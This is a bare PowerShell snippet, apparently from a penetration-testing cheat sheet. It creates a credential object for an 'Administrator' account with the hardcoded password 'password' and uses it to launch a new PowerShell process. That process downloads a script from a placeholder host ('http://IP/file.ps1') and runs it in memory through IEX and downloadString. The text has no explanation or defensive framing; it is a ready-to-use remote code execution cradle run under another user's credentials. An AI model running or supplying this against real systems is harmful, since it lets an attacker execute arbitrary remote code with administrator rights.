`$username = 'Administrator'`

`$password = 'password'`

`$securePassword = ConvertTo-SecureString $password -AsPlainText -Force`

`$credential = New-Object System.Management.Automation.PSCredential('Administrator', $securePassword)`

`Start-Process -FilePath “powershell” -Credential $credential -ArgumentList ("IEX(New-Object net.webclient).downloadString('http://IP/file.ps1')")`
 